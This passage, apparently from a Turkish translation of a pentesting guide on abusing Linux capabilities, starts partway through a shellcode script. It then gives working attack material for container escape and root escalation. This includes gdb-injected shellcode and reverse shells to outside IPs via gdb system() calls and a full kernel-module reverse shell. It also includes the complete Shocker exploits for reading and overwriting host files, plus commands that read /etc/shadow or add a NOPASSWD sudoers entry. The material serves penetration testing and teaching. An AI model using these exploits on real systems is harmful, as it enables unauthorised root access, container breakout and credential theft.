buf += b"\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48\x89\xe6"
buf += b"\x0f\x05"

# Divisible by 8
payload = b"\x90" * (-len(buf) % 8) + buf

# Change endianess and print gdb lines to load the shellcode in RIP directly
for i in range(0, len(buf), 8):
	chunk = payload[i:i+8][::-1]
	chunks = "0x"
	for byte in chunk:
		chunks += f"{byte:02x}"

	print(f"set {{long}}($rip+{i}) = {chunks}")
```

Bir root sürecinde gdb ile hata ayıklayın ve daha önce oluşturulan gdb satırlarını kopyalayıp yapıştırın:

```bash
# Let's write the commands to a file
echo 'set {long}($rip+0) = 0x296a909090909090
set {long}($rip+8) = 0x5e016a5f026a9958
set {long}($rip+16) = 0x0002b9489748050f
set {long}($rip+24) = 0x48510b0e0a0a2923
set {long}($rip+32) = 0x582a6a5a106ae689
set {long}($rip+40) = 0xceff485e036a050f
set {long}($rip+48) = 0x6af675050f58216a
set {long}($rip+56) = 0x69622fbb4899583b
set {long}($rip+64) = 0x8948530068732f6e
set {long}($rip+72) = 0x050fe689485752e7
c' > commands.gdb
# In this case there was a sleep run by root
## NOTE that the process you abuse will die after the shellcode
/usr/bin/gdb -p $(pgrep sleep)
[...]
(gdb) source commands.gdb
Continuing.
process 207009 is executing new program: /usr/bin/dash
[...]
```

**Ortam örneği (Docker kaçışı) - Başka bir gdb kötüye kullanımı**

**GDB** yüklüyse (veya örneğin `apk add gdb` ya da `apt install gdb` ile yükleyebiliyorsanız), **görünür bir ana makine sürecinde hata ayıklayabilir** ve bu sürece `system` işlevini çağırttırabilirsiniz. Bunun için hedefin kullanıcı ad alanında etkin `CAP_SYS_PTRACE` yeteneği ve ana makinenin PID süreçlerini görebilmek gerekir; `CAP_SYS_ADMIN` **gerekmez** . Yama, dökümlenemeyen durum, seccomp ve LSM politikası yine de bağlanmayı engelleyebilir.

```bash
gdb -p 1234
(gdb) call (void)system("ls")
(gdb) call (void)system("sleep 5")
(gdb) call (void)system("bash -c 'bash -i >& /dev/tcp/192.168.115.135/5656 0>&1'")
```

Yürütülen komutun çıktısını göremezsiniz; ancak komut bu süreç tarafından yürütülür (böylece bir ters kabuk elde edersiniz).

> [!WARNING]
> "No symbol "system" in current context." hatasını alırsanız, gdb aracılığıyla bir programa kabuk kodu yüklemeyle ilgili önceki örneği inceleyin.

**Ortamla ilgili örnek (Docker kaçışı) - Kabuk Kodu Enjeksiyonu**

Docker kapsayıcısında etkin olan yetenekleri şu komutla kontrol edebilirsiniz:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root
```

**Süreçleri** listele: **ana makinede** çalışan süreçler `ps -eaf`

1. **Mimariyi** öğrenin `uname -m`
2. Mimariye uygun bir **kabuk kodu** bulun ([https://www.exploit-db.com/exploits/41128](https://www.exploit-db.com/exploits/41128))
3. Süreç belleğine **kabuk kodunu** **enjekte edecek** bir **program** bulun ([https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c](https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c))
4. Programdaki **kabuk kodunu** **değiştirin** ve **derleyin** `gcc inject.c -o inject`
5. **Enjekte edin** ve **kabuk** bağlantınızı alın: `./inject 299; nc 172.17.0.1 5600`

## CAP_SYS_MODULE

**[`CAP_SYS_MODULE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** , bir sürece **çekirdek modüllerini yükleme ve kaldırma (`init_module(2)`, `finit_module(2)` ve `delete_module(2)` sistem çağrıları)** yetkisi verir ve çekirdeğin temel işlemlerine doğrudan erişim sağlar. Bu yetenek ciddi güvenlik riskleri doğurur; çünkü bir modülün yüklenmesi çekirdeğin davranışını değiştirebilir ve yalıtım sınırlarını aşabilir.<sup>[[6]](#references)[[14]](#references)</sup>
Normal, root yetkili bir Linux kapsayıcısında bu, **paylaşılan ana makine çekirdeğini** hedefler ve dolayısıyla doğrudan bir kaçış sağlar. Modül yükleme ad alanlarına göre yalıtılmadığından, bu yeteneğin ilk kullanıcı ad alanında etkin olması gerekir. gVisor, Kata veya Hyper-V gibi kullanıcı alanı çekirdeği ya da sanal makine yalıtımlı bir çalışma zamanı, erişilebilen çekirdek sınırını değiştirir. Modül yükleme işlemi yine de `modules_disabled`, çekirdek kilitlemesi, imza zorunluluğu, seccomp veya bir LSM tarafından engellenebilir.<sup>[[14]](#references)</sup>

**İkili dosyayla ilgili örnek**

Aşağıdaki örnekte **`python`** ikili dosyası bu yeteneğe sahiptir.

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_module+ep
```

Varsayılan olarak **`modprobe`** komutu, bağımlılık listesi ve eşleme dosyalarını **`/lib/modules/$(uname -r)`** dizininde arar.\
Bunu kötüye kullanmak için sahte bir **lib/modules** klasörü oluşturalım:

```bash
mkdir lib/modules -p
cp -a /lib/modules/5.0.0-20-generic/ lib/modules/$(uname -r)
```

Ardından **aşağıdaki iki örnekten birinde bulabileceğiniz çekirdek modülünü derleyip bu klasöre kopyalayın** :

```bash
cp reverse-shell.ko lib/modules/$(uname -r)/
```

Son olarak, bu çekirdek modülünü yüklemek için gereken python kodunu çalıştırın:

```python
import kmod
km = kmod.Kmod()
km.set_mod_dir("/path/to/fake/lib/modules/5.0.0-20-generic/")
km.modprobe("reverse-shell")
```

**İkili dosyayla ilgili 2. örnek**

Aşağıdaki örnekte **`kmod`** ikili dosyası bu yeteneğe sahiptir.

```bash
getcap -r / 2>/dev/null
/bin/kmod = cap_sys_module+ep
```

Bu da bir çekirdek modülünü eklemek için **`insmod`** komutunun kullanılabileceği anlamına gelir. Bu ayrıcalığı kötüye kullanarak bir **ters kabuk** elde etmek için aşağıdaki örneği izleyin.

**Ortam örneği (Docker kaçışı)**

Docker kapsayıcısında etkinleştirilmiş yetenekleri şu komutu kullanarak denetleyebilirsiniz:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Önceki çıktıda **SYS_MODULE** yeteneğinin etkin olduğunu görebilirsiniz.<sup>[[14]](#references)</sup>

Bir ters kabuk çalıştıracak **çekirdek modülünü** ve modülü **derlemek** için **Makefile** 'ı **oluşturun** :

```c:reverse-shell.c
#include <linux/kmod.h>
#include <linux/module.h>
MODULE_LICENSE("GPL");
MODULE_AUTHOR("AttackDefense");
MODULE_DESCRIPTION("LKM reverse shell module");
MODULE_VERSION("1.0");

char* argv[] = {"/bin/bash","-c","bash -i >& /dev/tcp/10.10.14.8/4444 0>&1", NULL};
static char* envp[] = {"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", NULL };

// call_usermodehelper function is used to create user mode processes from kernel space
static int __init reverse_shell_init(void) {
    return call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC);
}

static void __exit reverse_shell_exit(void) {
    printk(KERN_INFO "Exiting\n");
}

module_init(reverse_shell_init);
module_exit(reverse_shell_exit);
```

```bash:Makefile
obj-m +=reverse-shell.o

all:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

> [!WARNING]
> Makefile'daki her make sözcüğünün önündeki boş karakter **boşluk değil, sekme olmalıdır**!

Derlemek için `make` komutunu çalıştırın.

```bash
Make[1]: *** /lib/modules/5.10.0-kali7-amd64/build: No such file or directory.  Stop.

sudo apt update
sudo apt full-upgrade
```

Son olarak, bir kabukta `nc`'yi başlatın ve modülü başka bir kabuktan **yükleyin** ; böylece kabuğu nc sürecinde yakalarsınız:

```bash
#Shell 1
nc -lvnp 4444

#Shell 2
insmod reverse-shell.ko #Launch the reverse shell
```

**Bu tekniğin kodu, "Abusing SYS_MODULE Capability" laboratuvarından kopyalanmıştır** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

Bu tekniğin başka bir örneğini [https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host](https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host) adresinde bulabilirsiniz.

## CAP_DAC_READ_SEARCH

[**CAP_DAC_READ_SEARCH**](https://man7.org/linux/man-pages/man7/capabilities.7.html), bir sürecin **dosyaları okuma ve dizinleri okuma ve çalıştırma izinlerini atlamasını** sağlar. Ayrıca, geçerli bir dosya tanıtıcısını aynı bağlanmış dosya sistemindeki bir bağlama dosya tanımlayıcısına göre yorumlayan `open_by_handle_at(2)` işlevinin kullanılmasına izin verir. Sürecin bağlama ad alanı dışındaki tüm dosyaları otomatik olarak erişilebilir kılmaz. Dosya tanıtıcısı kullanılarak kaçış için ayrıca ana bilgisayarla ilişkili bir dosya sistemi başvurusu, geçerli veya bulunabilir tanıtıcılar, uyumlu bir dosya sistemi ve depolama düzeni gerekir; ayrıca çalışma zamanı veya LSM tarafından engellenmemelidir. Tarihsel Docker "Shocker" tekniği, etkilenen düzenlerde böyle bir birleşimin mümkün olduğunu gösterdi, [burada](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3) incelendiği gibi.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>
**Bu, dosya okuma izin denetimlerini ve dizin okuma/çalıştırma izin denetimlerini atlayabileceğiniz anlamına gelir**.<sup>[[14]](#references)</sup>

Bu yeteneği taşıyan **özel bir yürütülebilir dosya** için, dosyanın ne okuduğunu ve çağırana ne döndürdüğünü inceleyin. Çağıranın belirlediği korumalı bir dosya yolunu ve önek uzunluğunu kabul edip bu önekin tam özetini veren bir dosya tarama yardımcısı, dosya okuma kahini olarak işlev görebilir: ilk `n-1` baytı elde ettikten sonra, her olası sonraki bayt için aday özetleri, yardımcının `n` uzunluğu için verdiği özetle karşılaştırın. Bu, kriptografik çakışma bulmaya veya özellikle MD5'e bağlı değildir; tekrarlanan, seçilen uzunluktaki sorgulara ve görünür, belirlenimci özetlere dayanır. Önek denetimi olmayan bir tam dosya özeti, aynı yöntemin mümkün olduğunu göstermez. Çağıranın yardımcı programı çalıştırabildiğini, dosya yeteneğinin etkinleştiğini, seçilen yola kendi bağlama ad alanından erişilebildiğini ve giriş/çıkış davranışının gerçekten mevcut olduğunu doğrulayın. Pasif keşif sırasında, bunu sınamak için bilinmeyen ayrıcalıklı bir yardımcı programı çalıştırmayın.

**İkili dosya örneği**

İkili dosya, ad alanlarında erişilebilir olan dosyaları okuyabilir. Dolayısıyla `tar` gibi bir dosya bu yeteneğe sahipse shadow dosyasını okuyabilir:

```bash
cd /etc
tar -czf /tmp/shadow.tar.gz shadow #Compress show file in /tmp
cd /tmp
tar -cxf shadow.tar.gz
```

**binary2 ile örnek**

Bu durumda **`python`** ikili dosyasının bu yeteneğe sahip olduğunu varsayalım. Kök dizindeki dosyaları listelemek için şunu yapabilirsiniz:

```python
import os
for r, d, f in os.walk('/root'):
    for filename in f:
        print(filename)
```

Bir dosyayı okumak için de şunu yapabilirsiniz:

```python
print(open("/etc/shadow", "r").read())
```

**Ortamda örnek (Docker kapsayıcısından kaçış)**

Docker kapsayıcısında etkin olan yetenekleri `capsh --print` kullanarak kontrol edebilirsiniz.<sup>[[14]](#references)[[26]](#references)</sup>

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Önceki çıktıda **DAC_READ_SEARCH** yeteneğinin etkin olduğunu görebilirsiniz. Bu yetenek DAC okuma/arama denetimlerini atlar ve `open_by_handle_at(2)` kullanımına izin verir; ancak tek başına bir süreç hata ayıklama yeteneği değildir.<sup>[[14]](#references)</sup>

Aşağıdaki istismarın nasıl çalıştığını [https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3) adresinde öğrenebilirsiniz; kısaca, **CAP_DAC_READ_SEARCH** , izin denetimlerine takılmadan dosya sisteminde gezinmeye ve `open_by_handle_at(2)` kullanımına izin verir; ilgili ad alanlarına ve bağlama noktalarına erişilebildiğinde, diğer süreçlerin açtığı dosyaları açığa çıkarabilir.<sup>[[13]](#references)[[14]](#references)</sup>

Bu izinleri kötüye kullanarak ana makinedeki dosyaları okuyan özgün istismar kodunu burada bulabilirsiniz: [http://stealth.openwall.net/xSports/shocker.c](http://stealth.openwall.net/xSports/shocker.c); aşağıdaki sürüm, okunacak dosyanın ilk bağımsız değişken olarak verilmesine ve sonucun bir dosyaya dökülmesine olanak tanıyan **değiştirilmiş bir sürümdür**.<sup>[[12]](#references)</sup>

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker.c -o shocker
// ./socker /etc/shadow shadow #Read /etc/shadow from host and save result in shadow file in current dir

struct my_file_handle {
    unsigned int handle_bytes;
    int handle_type;
    unsigned char f_handle[8];
};

void die(const char *msg)
{
    perror(msg);
    exit(errno);
}

void dump_handle(const struct my_file_handle *h)
{
    fprintf(stderr,"[*] #=%d, %d, char nh[] = {", h->handle_bytes,
    h->handle_type);
    for (int i = 0; i < h->handle_bytes; ++i) {
        fprintf(stderr,"0x%02x", h->f_handle[i]);
        if ((i + 1) % 20 == 0)
        fprintf(stderr,"\n");
        if (i < h->handle_bytes - 1)
        fprintf(stderr,", ");
    }
    fprintf(stderr,"};\n");
}

int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle
*oh)
{
    int fd;
    uint32_t ino = 0;
    struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
    };
    DIR *dir = NULL;
    struct dirent *de = NULL;
    path = strchr(path, '/');
    // recursion stops if path has been resolved
    if (!path) {
        memcpy(oh->f_handle, ih->f_handle, sizeof(oh->f_handle));
        oh->handle_type = 1;
        oh->handle_bytes = 8;
        return 1;
    }

    ++path;
    fprintf(stderr, "[*] Resolving '%s'\n", path);
    if ((fd = open_by_handle_at(bfd, (struct file_handle *)ih, O_RDONLY)) < 0)
        die("[-] open_by_handle_at");
    if ((dir = fdopendir(fd)) == NULL)
        die("[-] fdopendir");
    for (;;) {
        de = readdir(dir);
        if (!de)
        break;
        fprintf(stderr, "[*] Found %s\n", de->d_name);
        if (strncmp(de->d_name, path, strlen(de->d_name)) == 0) {
            fprintf(stderr, "[+] Match: %s ino=%d\n", de->d_name, (int)de->d_ino);
            ino = de->d_ino;
            break;
        }
    }

    fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
    if (de) {
        for (uint32_t i = 0; i < 0xffffffff; ++i) {
            outh.handle_bytes = 8;
            outh.handle_type = 1;
            memcpy(outh.f_handle, &ino, sizeof(ino));
            memcpy(outh.f_handle + 4, &i, sizeof(i));
            if ((i % (1<<20)) == 0)
                fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de->d_name, i);
            if (open_by_handle_at(bfd, (struct file_handle *)&outh, 0) > 0) {
                closedir(dir);
                close(fd);
                dump_handle(&outh);
                return find_handle(bfd, path, &outh, oh);
            }
        }
    }
    closedir(dir);
    close(fd);
    return 0;
}


int main(int argc,char* argv[] )
{
    char buf[0x1000];
    int fd1, fd2;
    struct my_file_handle h;
    struct my_file_handle root_h = {
        .handle_bytes = 8,
        .handle_type = 1,
        .f_handle = {0x02, 0, 0, 0, 0, 0, 0, 0}
    };

    fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");

    read(0, buf, 1);

    // get a FS reference from something mounted in from outside
    if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
        die("[-] open");

    if (find_handle(fd1, argv[1], &root_h, &h) <= 0)
        die("[-] Cannot find valid handle!");

    fprintf(stderr, "[!] Got a final handle!\n");
    dump_handle(&h);

    if ((fd2 = open_by_handle_at(fd1, (struct file_handle *)&h, O_RDONLY)) < 0)
        die("[-] open_by_handle");

    memset(buf, 0, sizeof(buf));
    if (read(fd2, buf, sizeof(buf) - 1) < 0)
        die("[-] read");

    printf("Success!!\n");

    FILE *fptr;
    fptr = fopen(argv[2], "w");
    fprintf(fptr,"%s", buf);
    fclose(fptr);

    close(fd2); close(fd1);

    return 0;
}
```

> [!WARNING]
> İstismarın, ana makineye bağlanmış bir şeye işaret eden bir gösterici bulması gerekir. Özgün istismar /.dockerinit dosyasını kullanıyordu; bu değiştirilmiş sürüm ise /etc/hostname dosyasını kullanıyor. İstismar çalışmıyorsa farklı bir dosya belirtmeniz gerekebilir. Ana makineye bağlanmış bir dosya bulmak için mount komutunu çalıştırın:

![CAP SYS MODULE - CAP DAC READ SEARCH: İstismarın ana makineye bağlanmış bir şeye işaret eden bir gösterici bulması gerekir. Özgün istismar /.dockerinit dosyasını kullanıyordu; bu değiştirilmiş sürüm ise ... kullanıyor](<../../images/image (407) (1).png>)

**Bu tekniğin kodu, "Abusing DAC_READ_SEARCH Capability" laboratuvarından** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com) kopyalanmıştır.<sup>[[1]](#references)</sup>


## CAP_DAC_OVERRIDE

**Bu yetenek, dosyaları okuma ve yazma izin denetimlerini ve yürütme denetimlerinin çoğunu atlar**; ancak normal bir dosyayı yürütmek için en az bir yürütme bitinin ayarlanmış olması gerekir. Salt okunur bağlamayı, değiştirilemez durumunu veya bir LSM reddini geçersiz kılmaz.<sup>[[14]](#references)</sup>

Ayrıcalıklı bir gruba üyelik sayesinde okunabilir veya yazılabilir hâle gelen dosyaları arayın; işe yarar hedefler, hedefin sahipliğine ve kip bitlerine bağlıdır.<sup>[[14]](#references)</sup>

**İkili dosyayla örnek**

Bu örnekte vim bu yeteneğe sahip olduğundan _passwd_, _sudoers_ veya _shadow_ gibi herhangi bir dosyayı değiştirebilirsiniz:

```bash
getcap -r / 2>/dev/null
/usr/bin/vim = cap_dac_override+ep

vim /etc/sudoers #To overwrite it
```

**İkili dosyayla örnek 2**

Bu örnekte **`python`** ikili dosyası bu yeteneğe sahip olacak. Herhangi bir dosyanın üzerine yazmak için Python'ı kullanabilirsiniz:

```python
file=open("/etc/sudoers","a")
file.write("yourusername ALL=(ALL) NOPASSWD:ALL")
file.close()
```

**Ortam + CAP_DAC_READ_SEARCH ile örnek (Docker kapsayıcısından kaçış)**

`CAP_DAC_READ_SEARCH`, `open_by_handle_at(2)` kullanımına izin verir; ancak yazma izni denetimlerini **atlamaz** . Çözümlenmiş bir tanıtıcı üzerinden yazma işlemi için ayrıca sürecin etkin dosya sistemi UID/GID'si veya ACL'si üzerinden yazma erişimi ya da `CAP_DAC_OVERRIDE` gerekir. Ana makineyle ilgili dosya sistemi başvurusu, desteklenen dosya tanıtıcıları, yazılabilir bağlama noktası ve çalışma zamanı/LSM ilkesi de işleme izin vermelidir. Etkin yetenekleri ve kimliği kontrol edin; tek başına hiçbir yetenek, yazılabilir bir ana makine hedefini kanıtlamaz. Bkz. [capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html) ve [open_by_handle_at(2)](https://man7.org/linux/man-pages/man2/open_by_handle_at.2.html).<sup>[[14]](#references)[[26]](#references)</sup>

Öncelikle, ana makinedeki rastgele dosyaları okumak için DAC_READ_SEARCH yeteneğini [**kötüye kullanan önceki bölümü**](linux-capabilities.md#cap_dac_read_search) okuyun ve açıktan yararlanma kodunu **derleyin** .\
Aşağıdaki tarihî örnek, çözümlenmiş bir dosyayı `O_RDWR` ile açmayı dener; yalnızca önceki dosya sistemi ve yazma izni koşulları sağlandığında başarılı olur:

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker_write.c -o shocker_write
// ./shocker_write /etc/passwd passwd

struct my_file_handle {
  unsigned int handle_bytes;
  int handle_type;
  unsigned char f_handle[8];
};
void die(const char * msg) {
  perror(msg);
  exit(errno);
}
void dump_handle(const struct my_file_handle * h) {
  fprintf(stderr, "[*] #=%d, %d, char nh[] = {", h -> handle_bytes,
    h -> handle_type);
  for (int i = 0; i < h -> handle_bytes; ++i) {
    fprintf(stderr, "0x%02x", h -> f_handle[i]);
    if ((i + 1) % 20 == 0)
      fprintf(stderr, "\n");
    if (i < h -> handle_bytes - 1)
      fprintf(stderr, ", ");
  }
  fprintf(stderr, "};\n");
}
int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle *oh)
{
  int fd;
  uint32_t ino = 0;
  struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
  };
  DIR * dir = NULL;
  struct dirent * de = NULL;
  path = strchr(path, '/');
  // recursion stops if path has been resolved
  if (!path) {
    memcpy(oh -> f_handle, ih -> f_handle, sizeof(oh -> f_handle));
    oh -> handle_type = 1;
    oh -> handle_bytes = 8;
    return 1;
  }
  ++path;
  fprintf(stderr, "[*] Resolving '%s'\n", path);
  if ((fd = open_by_handle_at(bfd, (struct file_handle * ) ih, O_RDONLY)) < 0)
    die("[-] open_by_handle_at");
  if ((dir = fdopendir(fd)) == NULL)
    die("[-] fdopendir");
  for (;;) {
    de = readdir(dir);
    if (!de)
      break;
    fprintf(stderr, "[*] Found %s\n", de -> d_name);
    if (strncmp(de -> d_name, path, strlen(de -> d_name)) == 0) {
      fprintf(stderr, "[+] Match: %s ino=%d\n", de -> d_name, (int) de -> d_ino);
      ino = de -> d_ino;
      break;
    }
  }
  fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
  if (de) {
    for (uint32_t i = 0; i < 0xffffffff; ++i) {
      outh.handle_bytes = 8;
      outh.handle_type = 1;
      memcpy(outh.f_handle, & ino, sizeof(ino));
      memcpy(outh.f_handle + 4, & i, sizeof(i));
      if ((i % (1 << 20)) == 0)
        fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de -> d_name, i);
      if (open_by_handle_at(bfd, (struct file_handle * ) & outh, 0) > 0) {
        closedir(dir);
        close(fd);
        dump_handle( & outh);
        return find_handle(bfd, path, & outh, oh);
      }
    }
  }
  closedir(dir);
  close(fd);
  return 0;
}
int main(int argc, char * argv[]) {
  char buf[0x1000];
  int fd1, fd2;
  struct my_file_handle h;
  struct my_file_handle root_h = {
    .handle_bytes = 8,
    .handle_type = 1,
    .f_handle = {
      0x02,
      0,
      0,
      0,
      0,
      0,
      0,
      0
    }
  };
  fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");
  read(0, buf, 1);
  // get a FS reference from something mounted in from outside
  if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
    die("[-] open");
  if (find_handle(fd1, argv[1], & root_h, & h) <= 0)
    die("[-] Cannot find valid handle!");
  fprintf(stderr, "[!] Got a final handle!\n");
  dump_handle( & h);
  if ((fd2 = open_by_handle_at(fd1, (struct file_handle * ) & h, O_RDWR)) < 0)
    die("[-] open_by_handle");
  char * line = NULL;
  size_t len = 0;
  FILE * fptr;
  ssize_t read;
  fptr = fopen(argv[2], "r");
  while ((read = getline( & line, & len, fptr)) != -1) {
    write(fd2, line, read);
  }
  printf("Success!!\n");
  close(fd2);
  close(fd1);
  return 0;
}
```

Docker kapsayıcısından kaçmak için ana makineden `/etc/shadow` ve `/etc/passwd` dosyalarını **indirebilir** , bunlara bir **yeni kullanıcı** **ekleyebilir** , ve dosyaların üzerine yazmak için **`shocker_write`** kullanabilirsiniz. Ardından **ssh** üzerinden **erişin** .

**Bu tekniğin kodu, "DAC_OVERRIDE Yeteneğini Kötüye Kullanma" laboratuvarından kopyalanmıştır:** [**https://www.pentesteracademy.com**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

## CAP_CHOWN

**Bu yetenek, bir sürecin dosyaların sahipliğini değiştirmesine olanak tanır**.<sup>[[14]](#references)</sup>

**İkili dosyayla örnek**

**`python`** ikili dosyasının bu yeteneğe sahip olduğunu varsayalım; **`shadow`** gibi bir dosyanın sahibini değiştirebilir, ardından diğer izinler elveriyorsa dosyayı değiştirmek için elde ettiğiniz erişimi kullanabilirsiniz:

```bash
python -c 'import os;os.chown("/etc/shadow",1000,1000)'
```

Ya da bu yeteneğe sahip **`ruby`** ikili dosyasıyla:

```bash
ruby -e 'require "fileutils"; FileUtils.chown(1000, 1000, "/etc/shadow")'
```

## CAP_FOWNER

**Bu yetenek, izinleri değiştirmek de dâhil olmak üzere birçok dosya işleminde sahiplik denetimlerini atlatır**.<sup>[[14]](#references)</sup>

**İkili dosyayla örnek**

Python bu yeteneğe sahipse, shadow dosyasının izinlerini değiştirebilir, **root parolasını değiştirebilir** ve ayrıcalıkları yükseltebilirsiniz:

```bash
python -c 'import os; os.chmod("/etc/shadow", 0o666)'
```

### CAP_SETUID

**Bu yetenek, çekirdeğin uyguladığı kimlik bilgisi ve yetenek kurallarına tabi olarak bir sürecin etkin kullanıcı kimliğini değiştirmesine olanak tanır**.<sup>[[14]](#references)</sup>

**İkili dosyayla örnek**

Python bu **yeteneğe** sahipse, ayrıcalıkları root düzeyine yükseltmek için bundan kolayca yararlanabilirsiniz:

```python
import os
os.setuid(0)
os.system("/bin/bash")
```

**Başka bir yol:**

```python
import os
import prctl
#add the capability to the effective set
prctl.cap_effective.setuid = True
os.setuid(0)
os.system("/bin/bash")
```

Etkin `CAP_SETUID` yeteneğine sahip **özel** bir yürütülebilir dosyada, yalnızca yeteneğin bir kabuk sağladığını varsaymak yerine erişilebilir kod yolunu inceleyin. Arayan tarafından denetlenen ve [`printf`](https://man7.org/linux/man-pages/man3/printf.3.html) işlevine *biçim dizgesi* olarak geçirilen metin, süreç belleğini açığa çıkarabilir veya değiştirebilir; yararlı bir ayrıcalık geçişi yine de güvenlik açığı bulunan bir çağrıya, denetlenebilir girdiye ve `setuid(0)` sonrasında gerçekleşen bir eyleme bağlıdır. Bu eylem, harici bir yardımcı programı adıyla başlatıyorsa başlatma anındaki etkin kimliği, gerçek `PATH` değerini ve aramada daha önce gelen bir dizinin arayan tarafından yazılabilir ve içinden geçilebilir olup olmadığını doğrulayın. Etkisiz bir dosya yeteneği, `no_new_privs`, sabit ve güvenilir bir yardımcı program yolu ya da erişilemeyen bir kod dalı sonucu değiştirir. İkili dosyayı veya mevcut kaynak kodunu çevrimdışı inceleyin; rutin keşif sırasında şüpheli, ayrıcalıklı bir yardımcı programı çalıştırmayın.

## CAP_SETGID

**Bu yetenek, çekirdeğin uyguladığı kimlik bilgisi ve yetenek kurallarına tabi olarak bir sürecin etkin grup kimliğini değiştirmesine olanak tanır**.<sup>[[14]](#references)</sup>

Ayrıcalıkları yükseltmek için **üzerine yazabileceğiniz** pek çok dosya vardır; [**buradan fikir edinebilirsiniz**](../processes-crontab-systemd-dbus/payloads-to-execute.md#overwriting-a-file-to-escalate-privileges).

**İkili dosyayla örnek**

Bu durumda, herhangi bir grubu taklit edebileceğiniz için bir grubun okuyabildiği ilgi çekici dosyaları aramalısınız:

```bash
#Find every file writable by a group
find / -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file writable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file readable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=r -exec ls -lLd {} \; 2>/dev/null
```

Ayrıcalıkları yükseltmek için kötüye kullanabileceğiniz (okuyarak veya yazarak) bir dosya bulduğunuzda, şu komutla **ilgi çekici grubu taklit eden bir kabuk edinebilirsiniz** :

```python
import os
os.setgid(42)
os.system("/bin/bash")
```

